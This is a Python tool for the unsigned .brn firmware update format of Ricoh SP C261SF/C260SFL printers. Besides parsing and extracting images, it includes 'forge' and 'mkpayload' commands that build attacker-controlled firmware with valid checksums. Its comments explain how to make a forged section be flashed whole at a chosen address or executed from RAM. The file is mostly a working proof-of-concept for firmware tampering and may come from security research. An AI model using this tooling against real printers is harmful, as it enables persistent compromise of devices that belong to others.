#!/usr/bin/env python3
"""Ricoh SP C261SF/C260SFL (B07-24) .brn firmware image tool.

Pure-Python (stdlib only) parser for the 1.25.brn update image shipped in
259237.zip.  The file is exactly the byte stream the device's update path
(firmware_Update -> RDFirmwareData -> ReadFirmwareData -> UpdateFirmware)
consumes: one 24-byte little-endian header followed by `size` data bytes.

    +0x00 u32 magic      0x106E2A1B (1b 2a 6e 10) - sniffed in the print data stream
    +0x04 u08 type       0xD0 = program the data to flash at `target`
                         0xD1 = copy the data to RAM address `load` and execute it
          u24 id         0 in the vendor image (not checked)
    +0x08 u32 checksum   32-bit additive byte sum of all `size` data bytes
    +0x0C u32 size       number of data bytes that follow
    +0x10 u32 load       RAM address for type 0xD1 (0 in the vendor image)
    +0x14 u32 target     flash base address (0xF8000000 in the vendor image)
    +0x18 ...            data

There is no signature, MAC or keyed hash: the checksum is a sender-supplied
additive sum and the target address / length / type are plain header fields.

Inside the vendor data the boot ROM finds two sub-images, each with its own
24-byte header (magic 1b2a6d00, byte sum, size, load address, flash target):
    +0x000018  boot loader V1.01 (raw ARM,  0x1E8BC bytes, sum 0x008C32A3)
    +0x0A0018  application V1.25 (zlib,    0x86D4B4 bytes, sum 0x4737FAEB)
Those two inner sums are checked by the boot loader (BIOS) when it loads the images
("BIOSloadFirmware ... expected cs=..."), not by the update path.

Usage:
    brn_tool.py info     <image.brn>            parse + verify the sums
    brn_tool.py extract  <image.brn> <outdir>   dump loader.bin / main.bin
    brn_tool.py mkpayload <out.bin> [--size 0x1000]
    brn_tool.py mkcode    <out.bin> [--size 64]     ARM stub "mov r0,#0x42 ; bx lr"
    brn_tool.py forge <out.bin> --data <file> --target 0xF8020000
                 [--type 0xD0] [--id 0] [--load 0] [--sum ok|bad|zero]
        MODE: ok   = store the correct byte sum (what an attacker would do)
              bad  = store a wrong sum     (corrupted image)
              zero = store 0
"""
import argparse
import struct
import sys
import zlib
from pathlib import Path

MAGIC = 0x106E2A1B          # firmware image header / sniffed in the data stream
MAGIC_SUB = 0x006D2A1B      # sub-image header checked by the boot ROM


def byte_sum(buf):
    return sum(buf) & 0xFFFFFFFF


def parse(data):
    """Return the image header and the sub-image headers inside its data."""
    out = []
    if len(data) < 24:
        return out
    magic, w1, chk, size, load, target = struct.unpack_from("<6I", data, 0)
    if magic != MAGIC:
        return out
    out.append((0, "image", dict(type=data[4], id=w1 >> 8, checksum=chk, size=size,
                                 load=load, target=target)))
    end = min(len(data), 24 + size)
    off, needle = 24, struct.pack("<I", MAGIC_SUB)
    while True:
        off = data.find(needle, off, end)
        if off < 0 or off + 24 > end:
            break
        _, w1, chk, size, load, target = struct.unpack_from("<6I", data, off)
        if off + 24 + size <= end and data[off + 4] in (0xD0, 0xD1):
            name = {0x0B: "boot loader", 0x0A: "application"}.get(data[off + 7], "sub-image")
            out.append((off, name, dict(type=data[off + 4], id=data[off + 7], checksum=chk,
                                        size=size, load=load, target=target)))
        off += 4
    return out


def cmd_info(a):
    data = Path(a.image).read_bytes()
    print(f"file      : {a.image} ({len(data)} bytes)")
    for off, name, h in parse(data):
        body = data[off + 24: off + 24 + h["size"]]
        real = byte_sum(body)
        print(f"@0x{off:06X} {name:11s} magic=0x{struct.unpack_from('<I', data, off)[0]:08X} "
              f"type=0x{h['type']:02X} id=0x{h['id']:02X} checksum=0x{h['checksum']:08X} "
              f"size=0x{h['size']:X} load=0x{h['load']:08X} target=0x{h['target']:08X}")
        who = "update path" if off == 0 else "boot loader"
        print(f"          data 0x{off+24:X}..0x{off+24+h['size']:X} byte-sum=0x{real:08X} "
              f"-> {'MATCH' if real == h['checksum'] else 'MISMATCH'} (checked by the {who})")
        if body[:1] == b"\x78":
            z = zlib.decompressobj()
            plain = z.decompress(body, 1 << 30)
            print(f"          zlib stream: {len(plain)} bytes inflated, eof={z.eof}")


def cmd_extract(a):
    data = Path(a.image).read_bytes()
    out = Path(a.outdir)
    out.mkdir(parents=True, exist_ok=True)
    for off, name, h in parse(data):
        if off == 0:
            continue
        body = data[off + 24: off + 24 + h["size"]]
        fname = "loader" if h["id"] == 0x0B else "main" if h["id"] == 0x0A else f"sub{h['id']:02x}"
        if body[:1] == b"\x78":
            plain = zlib.decompressobj().decompress(body, 1 << 30)
            (out / f"{fname}.bin.z").write_bytes(body)
            (out / f"{fname}.bin").write_bytes(plain)
            print(f"{name}: header @0x{off:X} -> {out / (fname + '.bin')} "
                  f"({len(plain)} bytes, inflated)")
        else:
            (out / f"{fname}.bin").write_bytes(body)
            print(f"{name}: header @0x{off:X} -> {out / (fname + '.bin')} ({len(body)} bytes)")


def cmd_mkpayload(a):
    """Attacker-controlled section body with an unmistakable marker."""
    size = a.size
    data = bytearray(b"\xa5" * size)
    data[0:24] = b"B07-24 FORGED SECTION".ljust(24, b"\x00")
    # Loader-version record at 0x58: 0x0999 + 0x55AA tag (the vendor formatter
    # prints 0x0999 as "VH.57").  FWprogram() compares it with the running boot
    # ROM's record (flash 0x58, 0x0065 = "V1.01"):
    #   equal    -> only data[0xA0000:] is programmed (a combined image whose
    #               boot-loader part need not be rewritten; nothing if shorter);
    #   different -> the WHOLE section is programmed at the header's target.
    data[0x58:0x5C] = bytes.fromhex("9909aa55")
    Path(a.out).write_bytes(bytes(data))
    print(f"wrote {a.out}: {size} (0x{size:x}) bytes, marker at 0, 0x0999 version record at 0x58")


def cmd_mkcode(a):
    """Tiny ARM stub for a type-0xD1 section: mov r0,#0x42 ; bx lr ; padding."""
    code = bytes.fromhex("e3a00042e12fff1e")          # mov r0,#0x42 ; bx lr
    data = code.ljust(a.size, b"\x00")
    Path(a.out).write_bytes(data)
    print(f"wrote {a.out}: {len(data)} bytes (mov r0,#0x42 ; bx lr)")


def cmd_forge(a):
    body = Path(a.data).read_bytes()
    if a.type == 0xD1 and a.target is None:
        a.target = a.load
    s = byte_sum(body)
    chk = {"ok": s, "bad": (s ^ 0xFFFF) & 0xFFFFFFFF, "zero": 0}[a.sum]
    hdr = struct.pack("<6I", MAGIC, (a.id << 24) | a.type, chk, len(body), a.load,
                      a.target if a.target is not None else 0)
    Path(a.out).write_bytes(hdr + body)
    print(f"wrote {a.out}: header magic=1b2a6e10 type=0x{a.type:02X} id=0x{a.id:02X} "
          f"checksum=0x{chk:08X} size={len(body)} load=0x{a.load:08X} "
          f"target=0x{a.target:08X} (true byte sum 0x{s:08X}); {len(body) + 24} bytes")


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sp = ap.add_subparsers(dest="cmd", required=True)
    p = sp.add_parser("info"); p.add_argument("image"); p.set_defaults(fn=cmd_info)
    p = sp.add_parser("extract"); p.add_argument("image"); p.add_argument("outdir"); p.set_defaults(fn=cmd_extract)
    p = sp.add_parser("mkpayload"); p.add_argument("out"); p.add_argument("--size", type=lambda x: int(x, 0), default=0x1000)
    p.set_defaults(fn=cmd_mkpayload)
    p = sp.add_parser("mkcode"); p.add_argument("out"); p.add_argument("--size", type=lambda x: int(x, 0), default=64)
    p.set_defaults(fn=cmd_mkcode)
    p = sp.add_parser("forge"); p.add_argument("out")
    p.add_argument("--data", required=True); p.add_argument("--type", type=lambda x: int(x, 0), default=0xD0)
    p.add_argument("--id", type=lambda x: int(x, 0), default=0)
    p.add_argument("--load", type=lambda x: int(x, 0), default=0)
    p.add_argument("--target", type=lambda x: int(x, 0)); p.add_argument("--sum", choices=["ok", "bad", "zero"], default="ok")
    p.set_defaults(fn=cmd_forge)
    a = ap.parse_args()
    a.fn(a)


if __name__ == "__main__":
    sys.exit(main())
